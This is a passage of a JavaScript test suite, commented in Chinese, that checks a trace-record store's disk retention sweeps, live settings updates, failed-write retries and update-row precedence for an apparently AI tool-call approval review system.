  assert.deepEqual(first.deleted, [], '三个文件都还在新文件保护期内');
  assert.equal(first.protected, 3);
  assert.equal(first.overshoot, true, '已超量');
  assert.ok(first.followUpMs !== undefined, '超量且有保护时安排重查');
  assert.equal(timers.pending().length, 1, '恰有一个重查计时器');
  // 推进到保护到期（a 最早到期），触发重查；期间没有任何新写入。
  clock.advance(10 * 60_000);
  assert.equal(await timers.fireNext(), true);
  await until(() => store.lastSweep()?.at !== first.at, '闲后重查完成');
  const second = store.lastSweep();
  assert.deepEqual(second.deleted, ['a', 'b'], '保护到期后无需新写入即收敛到上限');
  assert.equal(fs.files.has('mem/c.jsonl'), true, '保留最新的 c');
  assert.equal(timers.pending().length, 0, '收敛后不再安排重查');
});

// ── ISS-601：读取不触发清扫；磁盘保留在每轮清扫开始前按当前设置刷新；设置保存经事件安排一轮清扫 ──────
//
// design §9.2：旧 `maxRecords`／`maxBytes` 不再限制读取；`diskKeepSessions`／`diskMaxBytes` 清扫时生效；§8.5 的重查时点是
// 保护到期、写入完成、会话结束与设置保存，读取记录不在其中。生产里设置页保存只原地更新 volatile 引用、不重启插件，
// 不经过 `runtime.reconfigure()`（只有启动与接受数据发送后调用）：保留参数必须在清扫开始前现读，否则存储一直按启动时的
// 值删除；保留键变化时宿主发 `loader/volatile-update`，入口调用 `runtime.onRetentionChanged()` 安排一轮延迟清扫（ISS-601）。

/** 建一个磁盘保留可热改、清扫计时器可控的运行时（真实临时目录、真实文件系统）。 */
function retentionRuntime(dir, initialTrace) {
  let trace = initialTrace;
  const timers = fakeTimers();
  const runtime = createRuntime({
    config: { read: () => ({ ok: true, cfg: { ui: { trace } } }) },
    lifecycle: createLifecycle({ stopWaitMs: 500 }),
    recordsDir: dir,
    // 这些用例只写入已结束的会话文件；清扫需要“已结束”的宿主事实，不能按文件时间猜。
    isSessionLive: () => false,
    setTimeout: timers.setTimeout,
    clearTimeout: timers.clearTimeout,
    writeAudit: () => {},
    log: { warn: () => {} },
  });
  return { runtime, timers, setTrace: (next) => { trace = next; } };
}

/** 直接写一个已结束会话的旧文件，mtime 设为若干小时前：越过 5 分钟活跃保护与 10 分钟新文件保护，只要清扫跑起来就是候选。 */
function writeOldSessionFile(dir, name, hoursAgo) {
  const file = join(dir, `${name}.jsonl`);
  writeFileSync(file, `${JSON.stringify({ reviewId: `${name}:x:review:1`, schemaVersion: SCHEMA_VERSION, sessionId: name, approvalId: '1', kind: 'review', finalOutcome: 'allowed-once' })}\n`, 'utf8');
  const stamp = new Date(Date.now() - hoursAgo * 3600_000);
  utimesSync(file, stamp, stamp);
  return file;
}
const jsonlFiles = (dir) => readdirSync(dir).filter((name) => name.endsWith('.jsonl')).sort();

test('ISS-601／design §8.5：磁盘保留非零时读取列表与详情不触发清扫、不删除记录——清扫只在写入完成、会话结束、保护到期与设置保存后重查', async (t) => {
  const dir = makeDir(t);
  const { runtime, timers } = retentionRuntime(dir, { maxRecords: 50, maxBytes: 8192, diskKeepSessions: 1, diskMaxBytes: '' });
  await runtime.store.init();
  // 启动时 reconfigure 已按非零保留安排一次延迟清扫：先让它跑完（目录还是空的），此后目录里没有待触发的清扫。
  await runtime.store.flush();
  assert.equal(timers.pending().length, 0, '前置：没有待触发的清扫');
  assert.equal(runtime.store.stats().keepSessions, 1, '前置：存储按非零保留运行');
  for (const [name, hoursAgo] of [['a', 3], ['b', 2], ['c', 1]]) writeOldSessionFile(dir, name, hoursAgo);
  assert.deepEqual(jsonlFiles(dir), ['a.jsonl', 'b.jsonl', 'c.jsonl']);
  const sweepBefore = runtime.store.lastSweep();
  // 读取：列表与详情都不得安排或执行清扫。
  for (const name of ['a', 'b', 'c']) {
    const listed = await runtime.traceRecords(name);
    assert.equal(listed.status, 'ok');
    assert.equal(listed.records.length, 1, `${name} 的列表可读`);
    const detail = await runtime.traceRecord(name, '1');
    assert.equal(detail.status, 'ok');
    assert.equal(detail.record.finalOutcome, 'allowed-once');
  }
  assert.equal(timers.pending().length, 0, '读取不安排清扫');
  assert.equal(await timers.fireNext(), false, '读取没有留下任何待触发的清扫');
  assert.equal(runtime.store.lastSweep(), sweepBefore, '读取期间没有清扫运行');
  assert.equal(runtime.store.stats().swept, 0);
  assert.deepEqual(jsonlFiles(dir), ['a.jsonl', 'b.jsonl', 'c.jsonl'], '读取不删除记录');
  // 对照：同样状态下显式清扫会按保留上限删除——读取确实本可能触发删除。
  const report = await runtime.store.sweep();
  assert.deepEqual(report.deleted, ['a', 'b'], '三个无保护的旧文件按 diskKeepSessions=1 删到只剩最新一个');
  assert.deepEqual(jsonlFiles(dir), ['c.jsonl']);
  await runtime.stop();
});

test('ISS-601／design §9.2：diskKeepSessions 保存为留空（不限）后，写入触发的下一次清扫按新值不删除；停止收尾的清扫同样不删', async (t) => {
  const dir = makeDir(t);
  const { runtime, timers, setTrace } = retentionRuntime(dir, { diskKeepSessions: 1, diskMaxBytes: '' });
  await runtime.store.init();
  await runtime.store.flush();
  for (const [name, hoursAgo] of [['a', 3], ['b', 2], ['c', 1]]) writeOldSessionFile(dir, name, hoursAgo);
  // 设置页把会话数上限清空为 ''（不限）。保存不经过 reconfigure：存储里的值仍是 1，
  // 旧实现下一次清扫会把 a、b 删掉——用户以为已经停止清扫。
  setTrace({ diskKeepSessions: '', diskMaxBytes: '' });
  assert.equal(runtime.store.stats().keepSessions, 1, '前置：存储尚未得知新值');
  const sweepBefore = runtime.store.lastSweep();
  assert.equal(await runtime.store.record(entry({ sessionId: 'd', approvalId: 'd1', callId: 'd1' })), true);
  assert.equal(await timers.fireNext(), true, '写入完成后安排了一次延迟清扫');
  await until(() => runtime.store.lastSweep() !== sweepBefore, '写入后的延迟清扫完成');
  const report = runtime.store.lastSweep();
  assert.equal(report.ran, false, '清扫开始前读到不限：两个维度都不限，不运行删除');
  assert.equal(report.reason, 'disabled');
  assert.equal(runtime.store.stats().keepSessions, '', '存储已按当前设置刷新');
  assert.equal(runtime.store.stats().swept, 0);
  assert.deepEqual(jsonlFiles(dir), ['a.jsonl', 'b.jsonl', 'c.jsonl', 'd.jsonl'], '没有记录被删除');
  // 停止收尾的清扫同样按新值。
  await runtime.stop();
  assert.equal(runtime.store.lastSweep().ran, false, '停止时的清扫也按不限不运行');
  assert.deepEqual(jsonlFiles(dir), ['a.jsonl', 'b.jsonl', 'c.jsonl', 'd.jsonl']);
});

test('ISS-601／design §9.2：磁盘保留保存为非零后，下一次清扫按新值执行——会话数与总字节两个维度都在清扫时生效', async (t) => {
  const dir = makeDir(t);
  const { runtime, setTrace } = retentionRuntime(dir, { diskKeepSessions: '', diskMaxBytes: '' });
  await runtime.store.init();
  await runtime.store.flush();
  for (const [name, hoursAgo] of [['a', 3], ['b', 2], ['c', 1]]) writeOldSessionFile(dir, name, hoursAgo);
  assert.equal(runtime.store.stats().keepSessions, '', '前置：启动时两个维度都不限');
  // 启用会话数上限 1：保存不经过 reconfigure，清扫开始前才读到。
  setTrace({ diskKeepSessions: 1, diskMaxBytes: '' });
  let report = await runtime.store.sweep();
  assert.deepEqual(report.deleted, ['a', 'b'], '按新上限 1 删到只剩最新会话');
  assert.deepEqual(jsonlFiles(dir), ['c.jsonl']);
  assert.equal(runtime.store.stats().keepSessions, 1, '存储已按当前设置刷新');
  // 总字节维度：再放两个旧文件，上限设为一个文件的大小——三个同样大小的文件共三倍，删最旧两个。
  writeOldSessionFile(dir, 'a', 3);
  writeOldSessionFile(dir, 'b', 2);
  const oneFile = statSync(join(dir, 'c.jsonl')).size;
  setTrace({ diskKeepSessions: '', diskMaxBytes: oneFile });
  assert.equal(runtime.store.stats().maxDiskBytes, '', '前置：存储尚未得知新值');
  report = await runtime.store.sweep();
  assert.deepEqual(report.deleted, ['a', 'b'], '按总字节上限删最旧两个');
  assert.equal(report.bytes, oneFile, '删除后总量不超过上限');
  assert.deepEqual(jsonlFiles(dir), ['c.jsonl']);
  assert.equal(runtime.store.stats().keepSessions, '');
  assert.equal(runtime.store.stats().maxDiskBytes, oneFile);
  await runtime.stop();
});

test('ISS-601／design §8.5：磁盘保留从留空保存为非零后，设置保存事件安排一轮延迟清扫——不写入、不显式 sweep 也按新值收敛', async (t) => {
  const dir = makeDir(t);
  const { runtime, timers, setTrace } = retentionRuntime(dir, { diskKeepSessions: '', diskMaxBytes: '' });
  await runtime.store.init();
  await runtime.store.flush();
  for (const [name, hoursAgo] of [['a', 3], ['b', 2], ['c', 1]]) writeOldSessionFile(dir, name, hoursAgo);
  assert.equal(timers.pending().length, 0, '前置：启动时不限，没有安排清扫');
  assert.equal(runtime.store.stats().keepSessions, '');
  const sweepBefore = runtime.store.lastSweep();
  // 设置页把会话数上限改为 1：保存只原地更新 volatile 引用，不经过 reconfigure，也不读取记录。
  setTrace({ diskKeepSessions: 1, diskMaxBytes: '' });
  assert.equal(timers.pending().length, 0, '保存本身没有安排清扫——这正是缺口：要等下一次写入、会话结束或停止');
  assert.equal(runtime.store.stats().keepSessions, '', '存储尚未得知新值');
  // 宿主发 loader/volatile-update（入口接线只对保留键转发）：只安排延迟清扫，不立即删除。
  runtime.onRetentionChanged();
  assert.equal(runtime.store.stats().keepSessions, 1, '保留参数已按当前设置刷新');
  assert.equal(timers.pending().length, 1, '安排了一轮延迟清扫');
  assert.equal(runtime.store.lastSweep(), sweepBefore, '调用本身不运行清扫');
  assert.deepEqual(jsonlFiles(dir), ['a.jsonl', 'b.jsonl', 'c.jsonl'], '延迟清扫到点前不删除');
  assert.equal(await timers.fireNext(), true);
  await until(() => runtime.store.lastSweep() !== sweepBefore, '延迟清扫完成');
  assert.deepEqual(runtime.store.lastSweep().deleted, ['a', 'b'], '不写入、不显式 sweep：按新上限 1 删到只剩最新会话');
  assert.deepEqual(jsonlFiles(dir), ['c.jsonl']);
  assert.equal(timers.pending().length, 0, '收敛后不再安排清扫');
  // 改回留空（不限）的事件同样只刷新参数：两个维度都不限时不安排清扫，已删除的不会回来，其余文件保留。
  setTrace({ diskKeepSessions: '', diskMaxBytes: '' });
  runtime.onRetentionChanged();
  assert.equal(runtime.store.stats().keepSessions, '');
  assert.equal(timers.pending().length, 0, '不限时不安排清扫');
  assert.deepEqual(jsonlFiles(dir), ['c.jsonl']);
  await runtime.stop();
});

test('退役的记录读取设置热改不影响列表与详情：旧 maxRecords/maxBytes 与配置读失败都不再限制读取或裁剪', async (t) => {
  const dir = makeDir(t);
  let trace = { maxRecords: 1, maxBytes: 8192 };
  let readResult = null;
  const runtime = createRuntime({
    config: { read: () => readResult ?? { ok: true, cfg: { ui: { trace } } } },
    lifecycle: createLifecycle({ stopWaitMs: 500 }),
    recordsDir: dir,
    writeAudit: () => {},
    log: { warn: () => {} },
  });
  await runtime.store.init();
  for (const id of ['a1', 'a2', 'a3']) {
    assert.equal(await runtime.store.record(entry({ approvalId: id, callId: id, kind: 'settle', finalOutcome: 'allowed-once', decisionSource: 'model' })), true);
  }
  await runtime.store.flush();
  const file = join(dir, 's1.jsonl');
  assert.equal((await runtime.traceRecords('s1')).records.length, 3, '前置：旧 maxRecords 已不限制列表');
  trace = { maxRecords: 50, maxBytes: 8192 };
  let listed = await runtime.traceRecords('s1');
  assert.equal(listed.records.length, 3, '放大旧值仍是全部三条');
  assert.equal(listed.records[0].approvalId, 'a1');
  trace = { maxRecords: 0, maxBytes: 8192 };
  assert.equal((await runtime.traceRecords('s1')).records.length, 3, '旧 0 值不再让列表不读历史');
  assert.equal(readFileSync(file, 'utf8').split('\n').filter(Boolean).length, 3, '磁盘不变');
  trace = { maxRecords: 50, maxBytes: 10 };
  assert.equal((await runtime.traceRecord('s1', 'a1')).record.toolArgsSummary, 'npm run build', '旧 maxBytes=10 不再裁剪详情');
  // config 读失败：旧读取字段已不参与读取，列表与完整详情照常返回。
  readResult = { ok: false, reason: 'config unavailable' };
  assert.equal((await runtime.traceRecords('s1')).records.length, 3, '读失败仍返回全部列表');
  assert.equal((await runtime.traceRecord('s1', 'a1')).record.toolArgsSummary, 'npm run build', '读失败不退回任何旧字节上限');
  readResult = { ok: true, cfg: { ui: { trace: { maxRecords: 50, maxBytes: 10 } } }, degraded: true, reason: 'normalize failed' };
  listed = await runtime.traceRecords('s1');
  assert.equal(listed.records.length, 3, '归一失败时配置门给上次成功值，读取不受旧字段影响');
  assert.equal((await runtime.traceRecord('s1', 'a1')).record.toolArgsSummary, 'npm run build');
  readResult = null;
  trace = { maxRecords: 50, maxBytes: 8192 };
  assert.equal((await runtime.traceRecord('s1', 'a1')).record.toolArgsSummary, 'npm run build', '恢复后仍返回全文');
  await runtime.stop();
});

test('ISS-601／design §9.1：capture 热改走真实请求入口——已进入的请求仍按进入时的 full 落盘，之后进入的请求按 off', async (t) => {
  // 审查替身对第一个请求可阻塞：请求进入后卡在审查中，期间设置页把 capture 改为 off（宿主原地更新 volatile 引用，不经 reconfigure）。
  let releaseFirst;
  const firstGate = new Promise((resolve) => { releaseFirst = resolve; });
  let reviews = 0;
  const full = { prompt: 'PROMPT', input: 'INPUT', reasoning: 'REASONING', output: 'OUTPUT' };
  const env = harness({
    records: true,
    config: { ui: { trace: { capture: 'full' } } },
    review: async (binding, ctx) => {
      reviews += 1;
      ctx.onStage('reviewing');
      if (reviews === 1) await firstGate;
      return { kind: 'model-allow', modelOutcome: 'allow', risk: 'low', authorization: 'high', rationale: '委托范围内', attempts: 1, ...full };
    },
  });
  t.after(async () => {
    await env.runtime.stop();
    env.cleanup();
  });
  const first = env.request('s1', 'c-inflight');
  await until(() => reviews === 1, '第一个请求已进入审查');
  // 第一个请求在途时设置页把 capture 改为 off：它已按进入时的快照 full 落行，不改写。
  env.configInput.ui.trace.capture = 'off';
  releaseFirst();
  assert.equal(await first, 'allowed-once');
  await env.runtime.idle();
  assert.equal(await env.request('s1', 'c-after'), 'allowed-once');
  await env.runtime.idle();
  const rows = readFileSync(join(env.recordsDir, 's1.jsonl'), 'utf8').split('\n').filter(Boolean).map((line) => JSON.parse(line));
  const inflight = rows.filter((row) => row.callId === 'c-inflight');
  const after = rows.filter((row) => row.callId === 'c-after');
  assert.equal(inflight.length, 2, '已进入的请求写 review 与 settle 两行');
  assert.equal(after.length, 2, '热改后进入的请求写 review 与 settle 两行');
  for (const row of inflight) {
    assert.equal(row.capture, 'full', '在途请求按进入时的快照 full 落盘');
    for (const [field, value] of Object.entries(full)) assert.equal(row[field], value, `${field} 全文落盘`);
  }
  for (const row of after) {
    assert.equal(row.capture, 'off', '热改后进入的请求按 off 落盘');
    for (const field of Object.keys(full)) assert.equal(Object.hasOwn(row, field), false, `off 不写全文字段 ${field}`);
  }
});

// ── ISS-593：内存驻留受控 ──────────────────────────────────────────────────

test('ISS-599 记录：streamExit 白名单落盘；同一 reviewId+kind 的 exited-late 更新行以最新为准，重启后仍取最新行', async (t) => {
  const dir = makeDir(t);
  const store = createTraceStore({ dir });
  const reviewRow = entry({ streamExit: { status: 'unconfirmed', waitedMs: 1500 } });
  const settleRow = entry({ kind: 'settle', endedAt: 2000, finalOutcome: 'rejected', decisionSource: 'timeout', stage: 'reviewing', streamExit: { status: 'unconfirmed', waitedMs: 1500 } });
  assert.equal(await store.record(reviewRow), true);
  assert.equal(await store.record(settleRow), true);
  await store.flush();
  const path = join(dir, 's1.jsonl');
  const initial = readFileSync(path, 'utf8').trim().split('\n').map((line) => JSON.parse(line));
  assert.equal(initial.length, 2);
  assert.deepEqual(initial[0].streamExit, { status: 'unconfirmed', waitedMs: 1500 }, 'streamExit 在记录白名单内');
  assert.deepEqual(initial[1].streamExit, { status: 'unconfirmed', waitedMs: 1500 });
  // 实际退出后追加同一 `reviewId+kind` 的更新行：不按重复丢弃，读取以最新行为准。
  const late = { status: 'exited-late', waitedMs: 2300 };
  assert.equal(await store.record({ ...reviewRow, streamExit: late }), true, 'exited-late 更新行不被当作重复行');
  assert.equal(await store.record({ ...settleRow, streamExit: late, update: true }), true);
  await store.flush();
  assert.equal(readFileSync(path, 'utf8').trim().split('\n').length, 4, '更新行按同键追加，不覆盖旧行');
  const detail = await store.detail('s1', 'a1');
  assert.equal(detail.record.streamExit.status, 'exited-late', '详情读取最新行');
  assert.equal(detail.record.streamExit.waitedMs, 2300);
  assert.equal(detail.record.finalOutcome, 'rejected', '更新行保留原结算结果');
  assert.equal((await store.list('s1')).records.length, 1, '更新行不新增审批条目');
  // 重启回读：磁盘最后一行（更新行）胜出，不被旧行覆盖。
  const fresh = createTraceStore({ dir });
  const reread = await fresh.detail('s1', 'a1');
  assert.equal(reread.status, 'ok');
  assert.equal(reread.record.streamExit.status, 'exited-late');
  assert.equal(reread.record.streamExit.waitedMs, 2300);
  assert.equal(reread.record.finalOutcome, 'rejected');
});

test('ISS-593：单会话持续审批驻留全部已加载行（旧 maxRecords 不再裁剪）；列表返回全部，release 回收后可重读', async () => {
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  const store = createTraceStore({ dir: 'mem', fs, now: clock.now, maxRecords: 50 });
  // 百轮量级的持续审批：500 个审批各一行审查、一行结算。
  for (let round = 0; round < 500; round += 1) {
    await store.record(entry({ approvalId: `a${round}`, callId: `c${round}`, requestReason: `round ${round}` }));
    await store.record(entry({ kind: 'settle', approvalId: `a${round}`, callId: `c${round}`, requestReason: `round ${round}`, finalOutcome: 'allowed-once', decisionSource: 'model' }));
  }
  const stats = store.stats();
  assert.equal(stats.residentRows, 1000, `旧 maxRecords 不再把已加载行移出内存（实得 ${stats.residentRows}）`);
  assert.ok(fs.files.get('mem/s1.jsonl').content.trim().split('\n').length === 1000, '磁盘完整保留 1000 行');
  const listed = await store.list('s1');
  assert.equal(listed.records.length, 500, '列表返回全部 500 个审批');
  assert.equal(listed.records.at(-1).approvalId, 'a499', '最新审批在列');
  assert.equal(listed.records[0].approvalId, 'a0');
  const old = await store.detail('s1', 'a0');
  assert.equal(old.status, 'ok');
  assert.equal(old.record.requestReason, 'round 0');
  assert.equal(store.stats().residentRows, stats.residentRows, '读详情不增加驻留');
  // 旧窗口值的热改不再缩窗或放大（没有窗口逻辑）：列表仍返回全部。
  store.reconfigure({ maxRecords: 60 });
  assert.equal((await store.list('s1')).records.length, 500);
  store.reconfigure({ maxRecords: 10 });
  assert.equal((await store.list('s1')).records.length, 500);
  assert.equal(store.stats().residentRows, 1000);
  // 会话释放仍回收全部已加载行；之后重读按文件重放全部记录。
  assert.equal(store.release('s1'), true);
  assert.equal(store.stats().sessions, 0);
  assert.equal(store.stats().residentRows, 0);
  const reloaded = await store.list('s1');
  assert.equal(reloaded.records.length, 500);
  assert.equal((await store.detail('s1', 'a0')).record.requestReason, 'round 0');
});

test('ISS-593：旧窗口不再回收行，未持久化行在整个登记项中保留且不伪称已保存', async () => {
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  const store = createTraceStore({ dir: 'mem', fs, now: clock.now, maxRecords: 5 });
  const rowsBefore = store.bufferState().rows;
  await store.record(entry({ approvalId: 'a0', callId: 'c0' }));
  // 只让 a1 写失败：a2 起每次写入前都会定向重试 a1，但仍失败，故它继续留在缓冲（design §8.5）。
  fs.setAppendErrorFor((path, data) => data.includes('"approvalId":"a1"'));
  assert.equal(await store.record(entry({ approvalId: 'a1', callId: 'c1' })), false);
  for (let round = 2; round < 20; round += 1) await store.record(entry({ approvalId: `a${round}`, callId: `c${round}` }));
  const stats = store.stats();
  assert.equal(stats.residentRows, 20, `已加载行全部驻留，其中 1 行未持久化（实得 ${stats.residentRows}）`);
  assert.equal(store.hasUnpersisted('s1'), true, '写失败的行仍在内存');
  const listed = await store.list('s1');
  assert.equal(listed.hasUnpersisted, true);
  assert.equal((await store.detail('s1', 'a1')).record.persisted, false, '未持久化行仍如实标未持久化');
  assert.equal(listed.records.length, 20, '列表含全部已加载审批（旧窗口不再裁剪）');
  const flushed = await store.flush();
  assert.equal(flushed.ok, false);
  assert.equal(flushed.unpersisted, 1);
  assert.equal(flushed.sessions, 1);
  // 停止报告另带普通记录暂存读数（design §8.5 第 5 条）：这 1 行计入进程合计（另含其他用例仍在缓冲的行），字节与它实际持有的一致。
  assert.equal(flushed.records.rows - rowsBefore, 1);
  assert.ok(flushed.records.bytes > 0);
});

test('ISS-569／design §8.5：写失败行在后续写入前重试——成功改标已持久化，仍失败继续保留缓冲', async () => {
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  const store = createTraceStore({ dir: 'mem', fs, now: clock.now });
  // 打开失败确认未追加，可在后续写入前重试；结果不确定的失败（ENOSPC 等）按 §8.5 不重试，另见专门用例。
  fs.setAppendError(Object.assign(new Error('permission denied'), { code: 'EACCES' }));
  assert.equal(await store.record(entry({ approvalId: 'a1', callId: 'c1' })), false);
  assert.equal(await store.record(entry({ approvalId: 'a2', callId: 'c2' })), false);
  assert.equal(store.hasUnpersisted('s1'), true);
  // 故障解除：下一次写入前先重试 a1、a2，再写 a3；三行都落盘并解除未持久化标记。
  fs.setAppendError(null);
  assert.equal(await store.record(entry({ approvalId: 'a3', callId: 'c3' })), true);
  assert.equal(store.hasUnpersisted('s1'), false, '重试成功后不再标未持久化');
  const listed = await store.list('s1');
  assert.deepEqual(listed.records.map((row) => row.approvalId), ['a1', 'a2', 'a3']);
  assert.equal(listed.hasUnpersisted, false);
  assert.deepEqual(
    fs.files.get('mem/s1.jsonl').content.trim().split('\n').map((line) => JSON.parse(line).approvalId),
    ['a1', 'a2', 'a3'],
    '重试行按原顺序补写，不与新行交错',
  );
  // 定向故障：只让 a4 失败。a5 写入前的重试仍失败，a4 继续留在内存缓冲，不得丢弃。
  fs.setAppendErrorFor((path, data) => data.includes('"approvalId":"a4"'));
  assert.equal(await store.record(entry({ approvalId: 'a4', callId: 'c4' })), false);
  assert.equal(await store.record(entry({ approvalId: 'a5', callId: 'c5' })), true);
  assert.equal(store.hasUnpersisted('s1'), true, '重试失败的行继续保留');
  const staged = await store.detail('s1', 'a4');
  assert.equal(staged.record.persisted, false);
  assert.equal(fs.files.get('mem/s1.jsonl').content.includes('"approvalId":"a4"'), false, '失败行未伪装成已落盘');
  assert.equal((await store.list('s1')).records.length, 5, '内存缓冲仍给回 a4');
});

test('ISS-599／design §8.5：同步入队不提前写后续行，review 与 settle 各写一行', async () => {
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  const store = createTraceStore({ dir: 'mem', fs, now: clock.now });
  // 同步入队 review+settle：旧补写重试会把尚未处理的 settle 提前写盘，造成三行且首行缺摘要。
  const review = store.record(entry({ approvalId: 'a1', callId: 'c1' }));
  const settle = store.record(entry({ kind: 'settle', approvalId: 'a1', callId: 'c1', stage: 'settled', finalOutcome: 'allowed-once', decisionSource: 'model' }));
  assert.deepEqual(await Promise.all([review, settle]), [true, true]);
  const rows = fs.files.get('mem/s1.jsonl').content.trim().split('\n').map((line) => JSON.parse(line));
  assert.equal(rows.length, 2, 'review 与 settle 各写一行，不把排队行提前写出');
  assert.equal(store.hasUnpersisted('s1'), false);
});

test('ISS-599／design §8.4：同键旧失败行在更新行落盘后不再补写，release/重启仍取最新 streamExit', async () => {
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  const store = createTraceStore({ dir: 'mem', fs, now: clock.now });
  // 初行 settle/unconfirmed 写失败；同期更新行 settle/exited-late 成功（重试初行仍失败）。
  fs.setAppendErrorFor((path, data) => data.includes('"approvalId":"a1"') && data.includes('"status":"unconfirmed"'));
  const initial = entry({ kind: 'settle', approvalId: 'a1', callId: 'c1', streamExit: { status: 'unconfirmed', waitedMs: 1500 } });
  assert.equal(await store.record(initial), false);
  const late = { status: 'exited-late', waitedMs: 2300 };
  assert.equal(await store.record(entry({ kind: 'settle', approvalId: 'a1', callId: 'c1', streamExit: late, update: true })), true);
  // 故障解除后，后续写入触发的重试不得把旧行追加到更新行之后。
  fs.setAppendErrorFor(null);
  assert.equal(await store.record(entry({ approvalId: 'a2', callId: 'c2' })), true);
  const a1 = fs.files.get('mem/s1.jsonl').content.trim().split('\n').map((line) => JSON.parse(line)).filter((row) => row.approvalId === 'a1');
  assert.deepEqual(a1.map((row) => row.streamExit?.status), ['exited-late'], '旧失败行被同键更新行取代，不再补写');
  assert.equal(store.release('s1'), true, '写链排空后可释放');
  assert.equal((await store.detail('s1', 'a1')).record.streamExit.status, 'exited-late', 'release 后仍取最新');
  const reread = createTraceStore({ dir: 'mem', fs, now: clock.now });
  assert.equal((await reread.detail('s1', 'a1')).record.streamExit.status, 'exited-late', '重启回读仍取最新');
});

test('ISS-599／design §8.4：窗口 0/1 或缩窗移走更新行后，旧失败行仍不得反超', async () => {
  for (const maxRecords of [0, 1, 2, 200]) {
    const clock = steppingClock();
    const fs = memStoreFs(clock.now);
    const store = createTraceStore({ dir: 'mem', fs, now: clock.now, maxRecords });
    fs.setAppendErrorFor((path, data) => data.includes('"approvalId":"a1"') && data.includes('"status":"unconfirmed"'));
    assert.equal(await store.record(entry({ kind: 'settle', approvalId: 'a1', callId: 'c1', streamExit: { status: 'unconfirmed', waitedMs: 1500 } })), false);
    assert.equal(await store.record(entry({ kind: 'settle', approvalId: 'a1', callId: 'c1', streamExit: { status: 'exited-late', waitedMs: 2300 }, update: true })), true);
    fs.setAppendErrorFor(null);
    assert.equal(await store.record(entry({ approvalId: 'a2', callId: 'c2' })), true);
    const a1 = fs.files.get('mem/s1.jsonl').content.trim().split('\n').map((line) => JSON.parse(line)).filter((row) => row.approvalId === 'a1');
    assert.deepEqual(a1.map((row) => row.streamExit?.status), ['exited-late'], `maxRecords=${maxRecords} 时旧失败行不得被补写`);
    assert.equal((await store.detail('s1', 'a1')).record.streamExit.status, 'exited-late', `maxRecords=${maxRecords} 内存/窗口外详情`);
    const reread = createTraceStore({ dir: 'mem', fs, now: clock.now });
    assert.equal((await reread.detail('s1', 'a1')).record.streamExit.status, 'exited-late', `maxRecords=${maxRecords} 重启回读`);
  }
  // 运行时缩窗：默认窗口下更新行已持久化，reconfigure(0) 把它移出内存后仍不得补写旧行。
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  const store = createTraceStore({ dir: 'mem', fs, now: clock.now });
  fs.setAppendErrorFor((path, data) => data.includes('"approvalId":"a1"') && data.includes('"status":"unconfirmed"'));
  assert.equal(await store.record(entry({ kind: 'settle', approvalId: 'a1', callId: 'c1', streamExit: { status: 'unconfirmed', waitedMs: 1500 } })), false);
  assert.equal(await store.record(entry({ kind: 'settle', approvalId: 'a1', callId: 'c1', streamExit: { status: 'exited-late', waitedMs: 2300 }, update: true })), true);
  store.reconfigure({ maxRecords: 0 });
  fs.setAppendErrorFor(null);
  assert.equal(await store.record(entry({ approvalId: 'a2', callId: 'c2' })), true);
  const a1 = fs.files.get('mem/s1.jsonl').content.trim().split('\n').map((line) => JSON.parse(line)).filter((row) => row.approvalId === 'a1');
  assert.deepEqual(a1.map((row) => row.streamExit?.status), ['exited-late'], '缩窗后旧失败行也不得反超');
});

test('ISS-599／design §8.5：更新行写成功后立即释放，无后续写也不误报未持久化', async () => {
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  const store = createTraceStore({ dir: 'mem', fs, now: clock.now });
  const rowsBefore = store.bufferState().rows;
  fs.setAppendErrorFor((path, data) => data.includes('"approvalId":"a1"') && data.includes('"status":"unconfirmed"'));
  assert.equal(await store.record(entry({ kind: 'settle', approvalId: 'a1', callId: 'c1', streamExit: { status: 'unconfirmed', waitedMs: 1500 } })), false);
  // 更新行写入前的重试仍失败，随后更新行成功；不再有后续写入触发清理。
  assert.equal(await store.record(entry({ kind: 'settle', approvalId: 'a1', callId: 'c1', streamExit: { status: 'exited-late', waitedMs: 2300 }, update: true })), true);
  assert.equal(store.hasUnpersisted('s1'), false, '最新行已持久化，旧失败行被取代');
  const listed = await store.list('s1');
  assert.equal(listed.hasUnpersisted, false);
  assert.equal((await store.detail('s1', 'a1')).record.persisted, true);
  const flushed = await store.flush();
  assert.equal(flushed.ok, true);
  assert.equal(flushed.unpersisted, 0);
  assert.equal(flushed.sessions, 0);
  // 被取代的旧失败行随更新行落盘一并释放：本实例的预留回到 0（进程合计另含其他用例仍在缓冲的行）。
  assert.equal(flushed.records.rows - rowsBefore, 0);
  assert.equal(store.release('s1'), true, '无未持久化行时立即释放');
  assert.equal(store.stats().sessions, 0);
  const reread = createTraceStore({ dir: 'mem', fs, now: clock.now });
  assert.equal((await reread.detail('s1', 'a1')).record.streamExit.status, 'exited-late');
});

test('ISS-593：persistedThrough 只保留仍有未持久化行的键，长会话不随写盘条数增长', async () => {
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  const store = createTraceStore({ dir: 'mem', fs, now: clock.now, maxRecords: 5 });
  for (let index = 0; index < 40; index += 1) await store.record(entry({ approvalId: `a${index}`, callId: `c${index}` }));
  assert.equal(store.stats().persistedKeys, 0, '全部已持久化后不保留取代判断键');
  fs.setAppendError(Object.assign(new Error('disk full'), { code: 'ENOSPC' }));
  await store.record(entry({ approvalId: 'bad1', callId: 'cb1' }));
  await store.record(entry({ approvalId: 'bad2', callId: 'cb2' }));
  assert.equal(store.hasUnpersisted('s1'), true);
  assert.equal(store.stats().persistedKeys, 0, '没有更晚持久化行时无需取代判断键');
  fs.setAppendError(null);
  await store.record(entry({ approvalId: 'good', callId: 'cg' }));
  assert.equal(store.stats().persistedKeys, 0);
});

// ── ISS-593：会话结束 release 与磁盘重放 ───────────────────────────────────
test('ISS-593：release 在写入静止后立即释放内存视图；无后续写入时列表与详情从磁盘重放', async (t) => {
  const dir = makeDir(t);
  const store = createTraceStore({ dir });
  await store.record(entry({ approvalId: 'a1', callId: 'c1' }));
  await store.record(entry({ kind: 'settle', approvalId: 'a1', callId: 'c1', endedAt: 2000, finalOutcome: 'allowed-once', decisionSource: 'model' }));
  await store.flush();
  assert.equal(store.stats().sessions, 1, '写入完成后登记项驻留内存');
